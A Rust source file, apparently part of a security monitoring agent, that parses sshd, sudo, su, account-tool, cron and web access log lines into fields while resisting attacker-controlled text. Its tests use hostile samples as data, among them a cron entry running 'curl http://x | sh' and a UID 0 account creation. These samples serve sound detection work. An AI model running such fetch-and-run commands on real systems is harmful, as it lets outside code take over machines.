// Copyright (c) 2026 Gembit Soultan Shirazi <gembit.soultan@gmail.com>. All rights reserved.
// SPDX-License-Identifier: MIT

//! Names what is in a log line, so rules can test and group by it.
//!
//! A line from a file says who wrote it only in its text, and `sshd` puts
//! the address and the user in a sentence. This finds them: the syslog
//! header, `sshd`, `sudo`, `su`, account tools, `cron` and web access logs in
//! the common and combined formats.
//!
//! Part of every line is chosen by whoever is attacking (a login name may be
//! `x from 10.0.0.1 port 22 ssh2`), so each format is read from the side the
//! attacker does not control, and an address is taken only if it is one.
//! Fields the sender already named are left as they are.

use std::net::IpAddr;
use std::ops::Range;

use wardeon_core::{Event, ecs};

/// The source given to lines of a web server's access log.
pub const WEB_ACCESS: &str = "web.access";
/// The source the agent gives a line it knows only the file of.
const FILE: &str = "file";

/// The most fields one line yields.
const MAX_FOUND: usize = 12;

/// What was found in a message: field names and where their values are.
#[derive(Default)]
struct Found {
    at: [(&'static str, u32, u32); MAX_FOUND],
    len: usize,
    /// Fields whose value is a fixed word.
    words: [(&'static str, &'static str); 2],
    source: Source,
    time_unix_nanos: Option<i64>,
}

#[derive(Default)]
enum Source {
    #[default]
    Same,
    Word(&'static str),
    Part(Range<usize>),
}

impl Found {
    /// Records that `name` is `part`, a piece of `all`.
    fn put(&mut self, name: &'static str, all: &str, part: &str) {
        let r = place(all, part);
        if let (Some(slot), Ok(a), Ok(b)) = (
            self.at.get_mut(self.len),
            u32::try_from(r.start),
            u32::try_from(r.end),
        ) && !part.is_empty()
        {
            *slot = (name, a, b);
            self.len += 1;
        }
    }

    fn address(&mut self, all: &str, part: &str) {
        // IPv6 scope ids (`fe80::1%eth0`) and brackets are not part of it.
        let part = part.trim_start_matches('[').trim_end_matches(']');
        if part.parse::<IpAddr>().is_ok() {
            self.put(ecs::SOURCE_IP, all, part);
        }
    }

    fn outcome(&mut self, action: &'static str, success: bool) {
        self.words = [
            (ecs::EVENT_ACTION, action),
            (
                ecs::EVENT_OUTCOME,
                if success { "success" } else { "failure" },
            ),
        ];
    }
}

/// Where `part`, a slice of `all`, is in it.
fn place(all: &str, part: &str) -> Range<usize> {
    let start = (part.as_ptr() as usize).wrapping_sub(all.as_ptr() as usize);
    start..start.saturating_add(part.len())
}

/// Finds and adds the fields in `event`'s message. Allocates nothing once
/// the event's buffers have grown.
pub fn decode(event: &mut Event) {
    let mut found = Found::default();
    {
        let all = event.message();
        let mut body = all;
        let mut program = event.source();
        if program == FILE {
            if let Some(h) = header(all) {
                body = h.body;
                program = h.program;
                found.source = Source::Part(place(all, program));
                found.time_unix_nanos = h.time_unix_nanos;
                if event.field(ecs::PROCESS_PID).is_none() {
                    found.put(ecs::PROCESS_PID, all, h.pid);
                }
            } else if web(all, &mut found) {
                found.source = Source::Word(WEB_ACCESS);
                program = WEB_ACCESS;
            }
        }
        match program {
            // From 9.8, OpenSSH logs as the program that serves one session.
            "sshd" | "sshd-session" | "sshd-auth" => {
                if program != "sshd" {
                    found.source = Source::Word("sshd");
                }
                sshd(all, body, &mut found);
            }
            "sudo" => sudo(all, body, &mut found),
            "su" => su(all, body, &mut found),
            "useradd" | "usermod" | "userdel" | "groupadd" | "gpasswd" | "passwd" | "chpasswd" => {
                accounts(all, body, &mut found);
            }
            "CRON" | "cron" | "crond" => cron(all, body, &mut found),
            _ => {}
        }
    }
    let Found {
        at,
        len,
        words,
        source,
        time_unix_nanos,
    } = found;
    for (name, a, b) in at.into_iter().take(len) {
        if event.field(name).is_none() {
            event.push_message_part(name, a as usize..b as usize);
        }
    }
    for (name, word) in words {
        if !name.is_empty() && event.field(name).is_none() {
            event.push_field(name, word);
        }
    }
    match source {
        Source::Same => {}
        Source::Word(w) => {
            event.set_source(w);
        }
        Source::Part(r) => event.set_source_from_message(r),
    }
    if let Some(t) = time_unix_nanos {
        event.set_time_unix_nanos(t);
    }
}

struct Header<'a> {
    program: &'a str,
    pid: &'a str,
    body: &'a str,
    time_unix_nanos: Option<i64>,
}

/// Reads a syslog line's `time host program[pid]: `, in the traditional
/// form (`Dec 29 12:00:01`) or with an ISO 8601 time.
fn header(line: &str) -> Option<Header<'_>> {
    let (time_unix_nanos, rest) = if line.as_bytes().first()?.is_ascii_digit() {
        let (stamp, rest) = line.split_once(' ')?;
        (Some(iso_time(stamp)?), rest)
    } else {
        // `Mmm dd hh:mm:ss `, always 16 bytes. It has no year and no zone,
        // so the time the agent read the line stands.
        let (stamp, rest) = line.split_at_checked(16)?;
        let b = stamp.as_bytes();
        let ok = b.first()?.is_ascii_uppercase()
            && b.get(3) == Some(&b' ')
            && b.get(6) == Some(&b' ')
            && b.get(9) == Some(&b':')
            && b.get(12) == Some(&b':')
            && b.get(15) == Some(&b' ');
        if !ok {
            return None;
        }
        (None, rest)
    };
    let (_host, rest) = rest.split_once(' ')?;
    let end = rest.find(|c: char| c == ':' || c == '[' || c.is_whitespace())?;
    let (program, rest) = rest.split_at_checked(end)?;
    let (pid, rest) = match rest.strip_prefix('[') {
        Some(r) => r.split_once(']')?,
        None => ("", rest),
    };
    let body = rest.strip_prefix(':')?.trim_start_matches(' ');
    let pid_ok = pid.bytes().all(|b| b.is_ascii_digit());
    (!program.is_empty() && pid_ok).then_some(Header {
        program,
        pid,
        body,
        time_unix_nanos,
    })
}

/// An ISO 8601 time with a zone, such as `2026-12-29T12:00:01.5+07:00`, in
/// nanoseconds since the Unix epoch.
fn iso_time(s: &str) -> Option<i64> {
    let b = s.as_bytes();
    let num = |from: usize, len: usize| -> Option<i64> {
        let part = s.get(from..from + len)?;
        part.bytes()
            .all(|b| b.is_ascii_digit())
            .then(|| part.parse().ok())
            .flatten()
    };
    if b.get(4) != Some(&b'-') || b.get(7) != Some(&b'-') || b.get(10) != Some(&b'T') {
        return None;
    }
    let (year, month, day) = (num(0, 4)?, num(5, 2)?, num(8, 2)?);
    let (hour, minute, second) = (num(11, 2)?, num(14, 2)?, num(17, 2)?);
    let mut rest = s.get(19..)?;
    let mut nanos = 0;
    if let Some(r) = rest.strip_prefix('.') {
        let digits = r.bytes().take_while(u8::is_ascii_digit).count();
        let mut scale = 100_000_000;
        for d in r.bytes().take(digits.min(9)) {
            nanos += i64::from(d - b'0') * scale;
            scale /= 10;
        }
        rest = r.get(digits..)?;
    }
    let offset = match rest.as_bytes().first()? {
        b'Z' => 0,
        sign @ (b'+' | b'-') => {
            let at = s.len() - rest.len() + 1;
            let colon = usize::from(rest.as_bytes().get(3) == Some(&b':'));
            let secs = num(at, 2)? * 3600 + num(at + 2 + colon, 2)? * 60;
            if *sign == b'-' { -secs } else { secs }
        }
        _ => return None,
    };
    if !(1..=12).contains(&month) || !(1..=31).contains(&day) || hour > 23 || minute > 59 {
        return None;
    }
    let secs =
        days_from_civil(year, month, day) * 86_400 + hour * 3600 + minute * 60 + second - offset;
    secs.checked_mul(1_000_000_000)?.checked_add(nanos)
}

/// Days since 1970-01-01, by Howard Hinnant's algorithm.
fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y.rem_euclid(400);
    let doy = (153 * ((m + 9) % 12) + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146_097 + doe - 719_468
}

/// `... <user> from <address> port <port>[ ssh2...]`, read from the end:
/// the user part is whatever the client sent.
fn from_port<'a>(all: &str, s: &'a str, found: &mut Found) -> Option<&'a str> {
    let (user, tail) = s.rsplit_once(" from ")?;
    let mut words = tail.split(' ');
    let address = words.next()?;
    found.address(all, address);
    if words.next() == Some("port")
        && let Some(port) = words.next()
    {
        number(ecs::SOURCE_PORT, all, port, found);
    }
    Some(user)
}

fn number(name: &'static str, all: &str, s: &str, found: &mut Found) {
    let digits = s.bytes().take_while(u8::is_ascii_digit).count();
    if (1..=10).contains(&digits) {
        found.put(name, all, s.get(..digits).unwrap_or(""));
    }
}

fn sshd(all: &str, body: &str, found: &mut Found) {
    if let Some(rest) = body.strip_prefix("Failed ") {
        // "Failed password for [invalid user ]NAME from ADDRESS port N ssh2"
        let Some((_method, rest)) = rest.split_once(" for ") else {
            return;
        };
        let rest = rest.strip_prefix("invalid user ").unwrap_or(rest);
        if let Some(user) = from_port(all, rest, found) {
            found.put(ecs::USER_NAME, all, user);
        }
        found.outcome("ssh-login", false);
    } else if let Some(rest) = body.strip_prefix("Accepted ") {
        // A name that logged in is a real account, so it has no space, and
        // what follows `ssh2:` may hold a certificate's free text.
        let Some((_method, rest)) = rest.split_once(" for ") else {
            return;
        };
        let Some((user, rest)) = rest.split_once(' ') else {
            return;
        };
        found.put(ecs::USER_NAME, all, user);
        if let Some(rest) = rest.strip_prefix("from ") {
            let mut words = rest.split(' ');
            if let Some(a) = words.next() {
                found.address(all, a);
            }
            if words.next() == Some("port")
                && let Some(p) = words.next()
            {
                number(ecs::SOURCE_PORT, all, p, found);
            }
        }
        found.outcome("ssh-login", true);
    } else if let Some(rest) = body.strip_prefix("Invalid user ") {
        if let Some(user) = from_port(all, rest, found) {
            found.put(ecs::USER_NAME, all, user);
        }
        found.outcome("ssh-unknown-user", false);
    } else if body.starts_with("Connection closed by")
        || body.starts_with("Disconnected from")
        || body.starts_with("Unable to negotiate with")
        || body.starts_with("banner exchange:")
        || body.starts_with("maximum authentication attempts exceeded")
        || body.starts_with("error: maximum authentication attempts exceeded")
    {
        // "... ADDRESS port N ...": the last address before a port.
        if let Some((head, tail)) = body.rsplit_once(" port ") {
            let address = head.rsplit(' ').next().unwrap_or("");
            found.address(all, address);
            number(ecs::SOURCE_PORT, all, tail, found);
        }
    }
}

/// `alice : [reason ; ]TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh -c x`
fn sudo(all: &str, body: &str, found: &mut Found) {
    let Some((user, rest)) = body.split_once(" : ") else {
        return pam(all, body, found);
    };
    found.put(ecs::USER_NAME, all, user.trim());
    // COMMAND comes last and is free text, so it is cut off first.
    let (rest, command) = match rest.split_once("COMMAND=") {
        Some((r, c)) => (r, c),
        None => (rest, ""),
    };
    let mut denied = false;
    for part in rest.split(" ; ") {
        let part = part.trim().trim_end_matches(" ;");
        if let Some(v) = part.strip_prefix("PWD=") {
            found.put(ecs::PROCESS_WORKING_DIRECTORY, all, v);
        } else if let Some(v) = part.strip_prefix("USER=") {
            found.put(ecs::USER_EFFECTIVE_NAME, all, v);
        } else if !part.is_empty() && !part.contains('=') {
            // "user NOT in sudoers", "3 incorrect password attempts", ...
            denied = true;
        }
    }
    if !command.is_empty() {
        found.put(ecs::PROCESS_COMMAND_LINE, all, command);
        let program = command.split(' ').next().unwrap_or("");
        found.put(ecs::PROCESS_EXECUTABLE, all, program);
    }
    found.outcome("sudo", !denied);
}

/// PAM's `...: authentication failure; logname=a uid=0 ... ruser=a rhost=  user=b`
fn pam(all: &str, body: &str, found: &mut Found) {
    let Some((_, rest)) = body.split_once("authentication failure;") else {
        return;
    };
    for word in rest.split(' ') {
        if let Some(v) = word.strip_prefix("user=") {
            found.put(ecs::USER_EFFECTIVE_NAME, all, v);
        } else if let Some(v) = word.strip_prefix("ruser=") {
            found.put(ecs::USER_NAME, all, v);
        } else if let Some(v) = word.strip_prefix("rhost=") {
            found.address(all, v);
        }
    }
    found.outcome("authentication", false);
}

/// `(to root) alice on pts/0`, `FAILED SU (to root) alice on pts/0`
fn su(all: &str, body: &str, found: &mut Found) {
    let failed = body.starts_with("FAILED ");
    let rest = body
        .strip_prefix("FAILED SU ")
        .or_else(|| body.strip_prefix("FAILED su "))
        .unwrap_or(body);
    if let Some((to, by)) = rest.strip_prefix("(to ").and_then(|r| r.split_once(") ")) {
        found.put(ecs::USER_EFFECTIVE_NAME, all, to);
        found.put(ecs::USER_NAME, all, by.split(' ').next().unwrap_or(""));
        found.outcome("su", !failed);
    } else {
        pam(all, body, found);
    }
}

/// `new user: name=eve, UID=1001, ...`, `add 'eve' to group 'sudo'`,
/// `password for 'root' changed by 'root'`
fn accounts(all: &str, body: &str, found: &mut Found) {
    if let Some(rest) = body.strip_prefix("new user: name=") {
        found.put(ecs::USER_NAME, all, rest.split(',').next().unwrap_or(""));
        if let Some((_, uid)) = rest.split_once(", UID=") {
            number("user.id", all, uid, found);
        }
        found.outcome("user-added", true);
    } else if let Some(rest) = body.strip_prefix("add '") {
        // The same line is written for the shadow group file, which is
        // `to shadow group`; both name the group.
        if let Some((user, rest)) = rest.split_once('\'')
            && let Some((_, group)) = rest.split_once("group '")
        {
            found.put(ecs::USER_NAME, all, user);
            found.put(ecs::GROUP_NAME, all, group.trim_end_matches('\''));
            found.outcome("group-member-added", true);
        }
    } else if let Some(rest) = body.strip_prefix("user ") {
        // gpasswd: "user eve added by root to group docker"
        if let Some((user, rest)) = rest.split_once(" added by ")
            && let Some((_, group)) = rest.split_once(" to group ")
        {
            found.put(ecs::USER_NAME, all, user);
            found.put(ecs::GROUP_NAME, all, group);
            found.outcome("group-member-added", true);
        }
    } else if body.contains("password") {
        let named = body
            .split_once("password for '")
            .and_then(|(_, r)| r.split_once('\''))
            .map(|(u, _)| u)
            .or_else(|| {
                body.split_once("password changed for ")
                    .map(|(_, r)| r.trim())
            });
        if let Some(user) = named {
            found.put(ecs::USER_NAME, all, user);
            found.outcome("password-changed", true);
        }
    }
}

/// `(root) CMD (command)`
fn cron(all: &str, body: &str, found: &mut Found) {
    if let Some((user, rest)) = body.strip_prefix('(').and_then(|r| r.split_once(") CMD (")) {
        found.put(ecs::USER_NAME, all, user);
        let command = rest.strip_suffix(')').unwrap_or(rest).trim();
        found.put(ecs::PROCESS_COMMAND_LINE, all, command);
    }
}

/// `ADDRESS IDENT USER [time] "METHOD TARGET VERSION" STATUS BYTES "REFERRER" "AGENT"`
fn web(line: &str, found: &mut Found) -> bool {
    let Some((address, rest)) = line.split_once(' ') else {
        return false;
    };
    if address.parse::<IpAddr>().is_err() {
        return false;
    }
    // The user comes from an `Authorization` header; `[time] "` ends it. A
    // server escapes `"` in the parts that follow, so each quoted part ends
    // at the first quote with no backslash before it.
    let Some((who, rest)) = rest.split_once(" [") else {
        return false;
    };
    let Some((_time, rest)) = rest.split_once("] \"") else {
        return false;
    };
    let Some((request, rest)) = quoted(rest) else {
        return false;
    };
    let mut words = rest.trim_start().splitn(3, ' ');
    let status = words.next().unwrap_or("");
    if status.len() != 3 || !status.bytes().all(|b| b.is_ascii_digit()) {
        return false;
    }
    found.address(line, address);
    if let Some((_, user)) = who.split_once(' ')
        && user != "-"
    {
        found.put(ecs::USER_NAME, line, user);
    }
    // A request that is not HTTP at all (a TLS hello on a plain port) keeps
    // its bytes as the target.
    let (method, target) = match request.split_once(' ') {
        Some((m, r)) if !m.is_empty() && m.bytes().all(|b| b.is_ascii_uppercase()) => {
            let target = match r.rsplit_once(' ') {
                Some((t, v)) if v.starts_with("HTTP/") => t,
                _ => r,
            };
            (m, target)
        }
        _ => ("", request),
    };
    found.put(ecs::HTTP_METHOD, line, method);
    found.put(ecs::URL_ORIGINAL, line, target);
    match target.split_once('?') {
        Some((path, query)) => {
            found.put(ecs::URL_PATH, line, path);
            found.put(ecs::URL_QUERY, line, query);
        }
        None => found.put(ecs::URL_PATH, line, target),
    }
    found.put(ecs::HTTP_STATUS, line, status);
    if let Some(bytes) = words.next() {
        number(ecs::HTTP_BYTES, line, bytes, found);
    }
    if let Some(rest) = words.next()
        && let Some((referrer, rest)) = rest.strip_prefix('"').and_then(quoted)
    {
        if referrer != "-" {
            found.put(ecs::HTTP_REFERRER, line, referrer);
        }
        if let Some((agent, _)) = rest.trim_start().strip_prefix('"').and_then(quoted)
            && agent != "-"
        {
            found.put(ecs::USER_AGENT, line, agent);
        }
    }
    true
}

/// Splits at the first `"` that has no backslash before it.
fn quoted(s: &str) -> Option<(&str, &str)> {
    let mut escaped = false;
    for (i, b) in s.bytes().enumerate() {
        match b {
            b'\\' if !escaped => escaped = true,
            b'"' if !escaped => return Some((s.get(..i)?, s.get(i + 1..)?)),
            _ => escaped = false,
        }
    }
    None
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;
    use wardeon_core::Limits;

    fn of(source: &str, message: &str) -> Event {
        let mut e = Event::new(1, source, Limits::DEFAULT);
        e.set_message(message);
        decode(&mut e);
        e
    }

    fn check(source: &str, message: &str, want: &[(&str, &str)]) {
        let e = of(source, message);
        for (n, v) in want {
            assert_eq!(e.field(n), Some(*v), "{n} in {message}");
        }
    }

    #[test]
    fn syslog_lines_name_their_program() {
        let e = of(
            "file",
            "Dec  9 04:05:06 web-1 sshd[812]: Failed password for root from 203.0.113.7 port 22 ssh2",
        );
        assert_eq!(e.source(), "sshd");
        assert_eq!(e.time_unix_nanos(), 1, "no year or zone, so not changed");
        assert_eq!(e.field(ecs::PROCESS_PID), Some("812"));
        assert_eq!(e.field(ecs::SOURCE_IP), Some("203.0.113.7"));
        let e = of(
            "file",
            "2026-12-29T19:10:57.250000+07:00 web-1 sshd-session[9]: Accepted publickey for bob from 2001:db8::1 port 5 ssh2: ED25519 SHA256:x",
        );
        assert_eq!(e.source(), "sshd");
        assert_eq!(e.time_unix_nanos(), 1_798_546_257_250_000_000);
        assert_eq!(e.field(ecs::SOURCE_IP), Some("2001:db8::1"));
        assert_eq!(e.field(ecs::EVENT_OUTCOME), Some("success"));
        let e = of("file", "just some text: here");
        assert_eq!((e.source(), e.field_count()), ("file", 0));
    }

    #[test]
    fn iso_times_convert() {
        for (s, want) in [
            ("1970-01-01T00:00:00Z", Some(0)),
            ("2000-02-29T12:00:00Z", Some(951_825_600)),
            ("2026-12-29T00:00:00-0330", Some(1_798_515_000)),
            ("2026-13-29T00:00:00Z", None),
            ("2026-12-29 00:00:00Z", None),
            ("2026-12-29T00:00:00", None),
        ] {
            assert_eq!(iso_time(s), want.map(|s| s * 1_000_000_000), "{s}");
        }
    }

    #[test]
    fn a_login_name_cannot_forge_the_address() {
        check(
            "sshd",
            "Failed password for invalid user x from 10.0.0.1 port 1 ssh2 from 203.0.113.7 port 4242 ssh2",
            &[
                (ecs::SOURCE_IP, "203.0.113.7"),
                (ecs::SOURCE_PORT, "4242"),
                (ecs::USER_NAME, "x from 10.0.0.1 port 1 ssh2"),
                (ecs::EVENT_OUTCOME, "failure"),
            ],
        );
        let e = of("sshd", "Failed password for x from nowhere port 1 ssh2");
        assert_eq!(e.field(ecs::SOURCE_IP), None);
    }

    #[test]
    fn sudo_su_and_accounts() {
        check(
            "sudo",
            "alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/tail -f /x ; USER=y",
            &[
                (ecs::USER_NAME, "alice"),
                (ecs::USER_EFFECTIVE_NAME, "root"),
                (ecs::PROCESS_COMMAND_LINE, "/usr/bin/tail -f /x ; USER=y"),
                (ecs::PROCESS_EXECUTABLE, "/usr/bin/tail"),
                (ecs::EVENT_OUTCOME, "success"),
            ],
        );
        check(
            "sudo",
            "eve : user NOT in sudoers ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/su",
            &[(ecs::USER_NAME, "eve"), (ecs::EVENT_OUTCOME, "failure")],
        );
        check(
            "su",
            "FAILED SU (to root) eve on pts/1",
            &[
                (ecs::USER_EFFECTIVE_NAME, "root"),
                (ecs::USER_NAME, "eve"),
                (ecs::EVENT_OUTCOME, "failure"),
            ],
        );
        check(
            "useradd",
            "new user: name=eve, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/1",
            &[(ecs::USER_NAME, "eve"), ("user.id", "0")],
        );
        check(
            "usermod",
            "add 'eve' to group 'sudo'",
            &[(ecs::USER_NAME, "eve"), (ecs::GROUP_NAME, "sudo")],
        );
        check(
            "gpasswd",
            "user eve added by root to group docker",
            &[(ecs::USER_NAME, "eve"), (ecs::GROUP_NAME, "docker")],
        );
        check(
            "CRON",
            "(root) CMD (curl http://x | sh)",
            &[
                (ecs::USER_NAME, "root"),
                (ecs::PROCESS_COMMAND_LINE, "curl http://x | sh"),
            ],
        );
    }

    #[test]
    fn web_access_lines_are_read_past_hostile_quotes() {
        let e = of(
            "file",
            r#"203.0.113.7 - bob [29/Dec/2026:12:00:01 +0700] "GET /a/../b?q=\"x\" y HTTP/1.1" 404 153 "http://r/" "sqlmap/1.8 \" 200""#,
        );
        assert_eq!(e.source(), WEB_ACCESS);
        for (n, v) in [
            (ecs::SOURCE_IP, "203.0.113.7"),
            (ecs::USER_NAME, "bob"),
            (ecs::HTTP_METHOD, "GET"),
            (ecs::URL_ORIGINAL, r#"/a/../b?q=\"x\" y"#),
            (ecs::URL_PATH, "/a/../b"),
            (ecs::HTTP_STATUS, "404"),
            (ecs::HTTP_BYTES, "153"),
            (ecs::HTTP_REFERRER, "http://r/"),
            (ecs::USER_AGENT, r#"sqlmap/1.8 \" 200"#),
        ] {
            assert_eq!(e.field(n), Some(v), "{n}");
        }
        let e = of(
            "file",
            r#"203.0.113.7 - - [29/Dec/2026:12:00:01 +0700] "\x16\x03\x01" 400 0 "-" "-""#,
        );
        assert_eq!(e.source(), WEB_ACCESS);
        assert_eq!(e.field(ecs::URL_ORIGINAL), Some(r"\x16\x03\x01"));
        assert_eq!(e.field(ecs::USER_AGENT), None);
    }

    #[test]
    fn a_field_the_sender_named_stands() {
        let mut e = Event::new(1, "sshd", Limits::DEFAULT);
        e.push_field(ecs::SOURCE_IP, "10.9.9.9");
        e.set_message("Failed password for root from 203.0.113.7 port 22 ssh2");
        decode(&mut e);
        assert_eq!(e.field(ecs::SOURCE_IP), Some("10.9.9.9"));
        assert_eq!(e.field_count(), 5);
    }

    #[test]
    fn broken_lines_never_panic() {
        let seeds = [
            "Dec  9 04:05:06 é sshd[812]: Failed password for invalid user é from 203.0.113.7 port 22 ssh2",
            "2026-12-29T19:10:57.25+07:00 h sudo: a : TTY=x ; PWD=/ ; USER=root ; COMMAND=/bin/sh",
            r#"203.0.113.7 - bob [29/Dec/2026:12:00:01 +0700] "GET /é?q HTTP/1.1" 404 153 "r" "a""#,
        ];
        let mut rng = 0x1234_5678_9abc_def1u64;
        let mut next = |n: usize| {
            rng ^= rng << 13;
            rng ^= rng >> 7;
            rng ^= rng << 17;
            (rng % n as u64) as usize
        };
        for round in 0..30_000 {
            let mut b = seeds.get(round % 3).unwrap().as_bytes().to_vec();
            for _ in 0..=next(5) {
                let i = next(b.len());
                if next(2) == 0 {
                    b.remove(i);
                } else {
                    b.insert(i, *b" :[]\"\\+-;='\xc3\xa9".get(next(14)).unwrap_or(&b' '));
                }
            }
            of("file", &String::from_utf8_lossy(&b));
        }
    }
}
